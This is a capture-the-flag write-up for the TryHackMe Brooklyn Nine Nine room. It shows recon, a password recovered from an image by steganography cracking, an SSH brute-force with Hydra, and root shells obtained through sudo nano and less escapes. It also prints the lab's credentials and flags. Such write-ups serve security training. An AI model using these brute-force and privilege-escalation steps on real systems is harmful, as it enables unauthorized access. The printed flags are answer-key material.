# TryHackMe — Brooklyn Nine Nine Writeup

## Recon
- Nmap (`-Pn -sT -p 21,22,80`) found: 21 FTP, 22 SSH, 80 HTTP
- Page source revealed image `brooklyn99.jpg`

## Steganography Path (Holt)
- Downloaded `brooklyn99.jpg`
- `stegseek brooklyn99.jpg /usr/share/wordlists/rockyou.txt`
  - Passphrase: `admin`
- Extracted `brooklyn99.jpg.out`:
  - `Holts Password: fluffydog12@ninenine`
- SSH: `ssh holt@TARGET`
- User flag: `ee11cbb19052e40b07aac0ca060c23ee`

## Privilege Escalation (nano)
- `sudo -l` → `(root) NOPASSWD: /bin/nano`
- GTFOBins: `sudo /bin/nano`
  - Press `Ctrl+R`, then `Ctrl+X`
  - Command: `reset; sh 1>&0 2>&0`
- Root shell achieved
- Root flag: `63a9f0ea7bb98050796b649e85481845`

## Alternative Path (FTP → Jake → less)
- Anonymous FTP → `note_to_jake.txt` hinted weak password
- Hydra brute-force SSH → `jake:987654321`
- `sudo -l` → `/usr/bin/less`
- `sudo less /etc/profile` → `!sh` → root

## Lessons
- Always inspect page source/network for hidden files
- Steganography can leak credentials
- `sudo -l` + GTFOBins is a standard privesc method
- Multiple paths to root exist; blue teams must fix all of them
